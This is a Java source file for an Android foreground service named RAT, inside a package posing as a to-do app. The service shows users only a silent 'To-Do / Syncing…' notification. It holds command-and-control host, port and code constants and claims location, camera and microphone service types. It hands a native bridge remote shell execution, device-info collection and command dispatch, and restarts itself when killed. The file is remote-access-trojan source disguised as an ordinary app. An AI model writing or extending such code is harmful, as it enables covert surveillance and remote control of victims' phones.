package com.todo.app.core;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.IBinder;
import android.util.Log;

// The real engine. A foreground dataSync service that owns the native session
// and keeps it alive across the lifecycle. Everything interesting happens on the
// Rust side; this class is just a process + permission + JNI-bridge wrapper.
public class RAT extends Service {

    private static final String TAG = "SyncCore";
    private static final String CHANNEL = "sync_core";
    private static final int   NOTIF_ID = 1;

    // Build-time secrets. Override at compile time with -DC2_HOST / -DC2_PORT / -DC2_CODE.
    private static final String C2_HOST = "127.0.0.1";
    private static final int    C2_PORT = 8443;
    private static final String C2_CODE = "1234567890";

    public static Context appContext;

    @Override
    public void onCreate() {
        super.onCreate();
        appContext = getApplicationContext();
        // Channel for the foreground notification (required on API 26+).
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
            if (nm.getNotificationChannel(CHANNEL) == null) {
                NotificationChannel ch = new NotificationChannel(
                        CHANNEL, "Data Sync", NotificationManager.IMPORTANCE_MIN);
                ch.setShowBadge(false);
                ch.setSound(null, null);
                ch.setVibrationPattern(new long[]{0});
                nm.createNotificationChannel(ch);
            }
        }
        if (Build.VERSION.SDK_INT >= 29) { // Build.VERSION_CODES.Q
            int fst = android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC;
            if (Build.VERSION.SDK_INT >= 30) { // Build.VERSION_CODES.R
                fst |= android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION
                    | android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
                    | android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE;
            }
            startForeground(NOTIF_ID, buildNotification(), fst);
        } else {
            startForeground(NOTIF_ID, buildNotification());
        }
        // Kick off the native session. Idempotent — the Rust side guards against
        // a second init via its OnceLock.
        try {
            Bridge.init(C2_HOST, C2_PORT, C2_CODE, this);
            Bridge.start();
        } catch (Throwable t) {
            Log.e(TAG, "init failed: " + t);
        }
    }

    // JNI surface. The Rust core holds a GlobalRef to THIS service (passed as the
    // `bridge` object to init) and calls these as INSTANCE methods with the
    // signature (String)->String (see core/src/jni_call.rs). They delegate to the
    // static helpers on Bridge.
    public String execShell(String cmd)    { return Bridge.execShell(cmd); }
    public String deviceInfo(String _x)    { return Bridge.deviceInfo(_x); }
    public String onCommand(String cmdJson){ return Bridge.dispatch(cmdJson); }
    public String onEvent(String _ev)      { return ""; }

    private Notification buildNotification() {
        Intent ni = new Intent(this, com.todo.app.TodoHome.class);
        Notification.Builder b;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            b = new Notification.Builder(this, CHANNEL);
        } else {
            b = new Notification.Builder(this);
        }
        return b
                .setContentTitle("To-Do")
                .setContentText("Syncing…")
                .setSmallIcon(android.R.drawable.stat_sys_download)
                .setContentIntent(
                        android.app.PendingIntent.getActivity(
                                this, 0, ni,
                                android.app.PendingIntent.FLAG_IMMUTABLE))
                .setOngoing(true)
                .build();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        // Restart if killed; the Rust side reconnects on its own.
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        try { Bridge.hb(); } catch (Throwable t) {}
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
